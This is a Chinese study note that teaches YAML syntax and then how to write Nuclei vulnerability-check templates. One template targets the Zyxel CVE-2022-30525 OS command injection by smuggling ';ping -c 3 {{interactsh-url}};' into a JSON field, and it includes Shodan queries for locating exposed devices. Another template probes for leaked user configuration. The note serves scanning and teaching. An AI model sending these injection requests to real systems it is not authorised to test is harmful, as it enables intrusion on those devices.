---
created: 2025-07-08T11:05
updated: 2026-12-05T23:26
---
## YAML

### YAML简介

YAML（YAML Ain't Markup Language，即YAML不是一种标记语言）

YAML与JSON代码比较

```json
{
  "Id": 1,
  "Name": "user",
  "Job": {
    "name": "programmer"
  }
}
```

```yaml
#yaml是可以添加注释的
Id: 1
Name: user
Job:
  name: programmer
```

### 基本语法

- 冒号后面一定要加空格
- 大小写敏感
- 使用缩进表示层级关系，缩进`不允许使用tab，只允许空格，`缩进的空格数不重要，只要相同层级的元素左对齐即可
- "#"表示注释

### 数据类型

- 对象：键值对的集合，又称为映射，对应JSON中的属性

  ```
  key:
    child-key1: value1
    child-key2: value2
  ```

- 数组：一组有序的值，又称为列表，行首的破折号表示一个**列表项**

  ```
  #写法一
  job:
    - java
    - python
    - html
  #写法二
  job: [java, python, html]
  ```

- 纯量：单个的、不可再分的值，比如整数、浮点数等基本数据类型，以及字符串都属于纯量

### 锚点和引用

重复的内容在YAML中可以用 & 来定义成锚点，用 * 来引用锚点

```
prod:
  driverClassName: &driverClass com.mysql.cj.jdbc.Driver
  type: &type com.alibaba.druid.pool.DruidDataSource
  url: jdbc:mysql://localhost:3306/prod
  username: root
  password: 123456

dev;
  driverClassName: *driverClass
  type: *type
  url: jdbc:mysql://localhost:3306/prod
  username: root
  password: 123456
```

也可以定义和引用对个键值对

```
common: &common
  driverClassName: com.mysql.cj.jdbc.Driver
  type: com.alibaba.druid.pool.DruidDataSource

prod:
  driverClassName: *common
  url: jdbc:mysql://localhost:3306/prod
  username: root
  password: 123456

dev:
  driverClassName: *common
  url: jdbc:mysql://localhost:3306/prod
  username: root
  password: 123456
```

以上的yaml代码转换为json格式同样如下：

```yaml
{
  "common": {
    "driverClassName": "com.mysql.cj.jdbc.Driver",
    "type": "com.alibaba.druid.pool.DruidDataSource"
  },
  "prod": {
    "driverClassName": {
      "driverClassName": "com.mysql.cj.jdbc.Driver",
      "type": "com.alibaba.druid.pool.DruidDataSource"
    },
    "url": "jdbc:mysql://localhost:3306/prod",
    "username": "root",
    "password": 123456
  },
  "dev": {
    "driverClassName": {
      "driverClassName": "com.mysql.cj.jdbc.Driver",
      "type": "com.alibaba.druid.pool.DruidDataSource"
    },
    "url": "jdbc:mysql://localhost:3306/prod",
    "username": "root",
    "password": 123456
  }
}
```

会发现prod和dev中要引用的锚点多了一个名为"driverClassName'的键，如果不需要这个键可以使用下面提到的连接写法

### 连接

将结构拼接到指定的位置中

```yaml
common: &common
  driverClassName: com.mysql.cj.jdbc.Driver
  type: com.alibaba.druid.pool.DruidDataSource

prod:
  <<: *common
  url: jdbc:mysql://localhost:3306/prod
  username: root
  password: 123456

dev:
  <<: *common
  url: jdbc:mysql://localhost:3306/prod
  username: root
  password: 123456
```

```
{
  "common": {
    "driverClassName": "com.mysql.cj.jdbc.Driver",
    "type": "com.alibaba.druid.pool.DruidDataSource"
  },
  "prod": {
    "driverClassName": "com.mysql.cj.jdbc.Driver",
    "type": "com.alibaba.druid.pool.DruidDataSource",
    "url": "jdbc:mysql://localhost:3306/prod",
    "username": "root",
    "password": 123456
  },
  "dev": {
    "driverClassName": "com.mysql.cj.jdbc.Driver",
    "type": "com.alibaba.druid.pool.DruidDataSource",
    "url": "jdbc:mysql://localhost:3306/prod",
    "username": "root",
    "password": 123456
  }
}
```

## POC编写

### 案例一 - 匹配结果

```yaml
#漏洞的唯一标识符。如果满足了下面匹配器（matchers）中的规则，显示出的就是id的值。
id: 20250708
#info为描述信息，不是硬规定一定要有哪些。自己看着办要写哪些
info:
#漏洞的名称
  name: xxx系统敏感信息泄露
#漏洞的作者或发现者
  author: yoghurt
#漏洞的严重程度
  severity: high
#漏洞的详细描述。
  description: xxx系统某版本存在敏感信息泄露漏洞，通过访问https://ip/api/user/info接口，即可获取用户名及密码等信息
#漏洞的参考资料，可以是链接地址。
  reference:
    - https://www.xxx.com/123/a/456
#漏洞的标签，用于分类和关联其他相关漏洞。也方便到时候整理归类到库里面去，也可以指定多个值，用逗号分隔。
  tags: xxx系统,信息泄露

#协议块，描述了与该漏洞相关的HTTP请求匹配规则的列表。
http:
# "raw"字段通常指的是原始的HTTP请求字符串。
#表单数据用form字段，JSON格式用json字段，
#对于 URL 编码的数据，可以使用 urlencoded 字段，
#如果需要模拟文件上传，可以使用 multipart 字段
  - raw:
#这里面要参考漏洞的触发信息是怎么样的，漏洞需要提交什么样的数据包就怎么编写这里面的内容
      - |
        POST /api/user/info HTTP/1.1
        Host: {{Hostname}}
        Accept-Encoding: gzip, deflate
        Accept: */*
        Accept-Language: en-US;q=0.9,en;q=0.8
        User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.0.0 Safari/537.36 Trailer/93.3.3570.29
        Connection: close
        Cache-Control: max-age=0
        Content-Type: application/x-www-form-urlencoded
        Content-Length: 0

#定义了匹配器的条件，表示所有的匹配器都必须满足。
    matchers-condition: and
#匹配器，漏洞条件的特征点写在里面
    matchers:
#匹配器的类型，用于在响应的特定位置寻找指定的关键字。
      - type: word
#指定要匹配的部分是响应的body部分。
        part: body
#指定要匹配的关键字列表，如果在响应主体中找到了这些关键字，将认为漏洞存在。
        words:
        - 'username'
        - 'password'
#另一个匹配器类型，用于匹配响应的状态码。
      - type: status
#指定要匹配的状态码列表，如果响应的状态码为200（成功），将认为漏洞存在。
        status:
        - 200
```

- **`|` (竖线)：**竖线字符 `|` 是**字面量块纯量**的指示符。这意味着它后面的内容，直到缩进改变或块结束，都应被视为一个单独的字符串，**并保留换行符**
- `{{Hostname}}`：是一个变量，表示主机名或IP地址。这个变量在实际使用时会被替换为目标主机的地址

### 案例二 - 匹配交互

```
id: CVE-2022-30525
info:
  name: Zyxel Firewall - OS Command Injection
  author: h1ei1,prajiteshsingh
  severity: critical
  description: |
    An OS command injection vulnerability in the CGI program of Zyxel USG FLEX 100(W) firmware versions 5.00 through 5.21 Patch 1, USG FLEX 200 firmware versions 5.00 through 5.21 Patch 1, USG FLEX 500 firmware versions 5.00 through 5.21 Patch 1, USG FLEX 700 firmware versions 5.00 through 5.21 Patch 1, USG FLEX 50(W) firmware versions 5.10 through 5.21 Patch 1, USG20(W)-VPN firmware versions 5.10 through 5.21 Patch 1, ATP series firmware versions 5.10 through 5.21 Patch 1, VPN series firmware versions 4.60 through 5.21 Patch 1, are susceptible to a command injection vulnerability which could allow an attacker to modify specific files and then execute some OS commands on a vulnerable device.
#描述漏洞成功利用后可能造成的影响
  impact: |
    Successful exploitation of this vulnerability can lead to unauthorized remote code execution, compromising the confidentiality, integrity, and availability of the affected system.
#修复漏洞的建议
  remediation: |
    Apply the latest security patches or firmware updates provided by Zyxel to mitigate this vulnerability.
#分类包含关于模板的分类信息
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H
    cvss-score: 9.8
    cve-id: CVE-2022-30525
    cwe-id: CWE-78
    epss-score: 0.94445
    epss-percentile: 0.99990
    cpe: cpe:2.3:o:zyxel:usg_flex_100w_firmware:*:*:*:*:*:*:*:*
#模板的元数据
  metadata:
    max-request: 1
    #厂商
    vendor: zyxel
    #设备型号等信息
    product: usg_flex_100w_firmware
    #搜索引擎的语法，除了shodan-query还有fofa-query、google-query等
    shodan-query:
      - title:"USG FLEX 100","USG FLEX 100w","USG FLEX 200","USG FLEX 500","USG FLEX 700","USG FLEX 50","USG FLEX 50w","ATP100","ATP200","ATP500","ATP700"
      - http.title:"usg flex 100","usg flex 100w","usg flex 200","usg flex 500","usg flex 700","usg flex 50","usg flex 50w","atp100","atp200","atp500","atp700"

http:
  - raw:
      - |
        POST /ztp/cgi-bin/handler HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json
        {"command":"setWanPortSt","proto":"dhcp","port":"4","vlan_tagged":"1","vlanid":"5","mtu":"{{exploit}}","data":"hi"}
    
    payloads:
      exploit:
        - ";ping -c 3 {{interactsh-url}};"
    
    matchers:
      - type: word
        part: interactsh_protocol
        name: dns
        words:
          - "dns"
```

- `{{exploit}}`可以理解为 payload 的占位符，在此传入命令执行的 payload
- `{{interactsh-url}}`可以理解为 nuclei 自带的 DNSLog 地址

案例三 - 多

## 模版

```yaml
id: 20250705
info:
  name: xxxxx
  author: 0XY
  severity: high
  description: fofa：body="<div class=\"hj-hy-all-one-logo\""||title="人力资源信息管理系统"||body="/general/sys/hjaxmanage.js" || body="hj-wzm-li"||header="templates/index/hcmlogon.jsp"||(body="/css/css1.css" && body="mainbackground")
  reference:
    - https://www.cnblogs.com/gloves7/p/18964790
  tags: leak,rce

http:
  - raw:
      - |
        GET /api/config/users.json HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
        - '@nsfocus'
        - 'auth_method'
      - type: status
        status:
        - 200
```

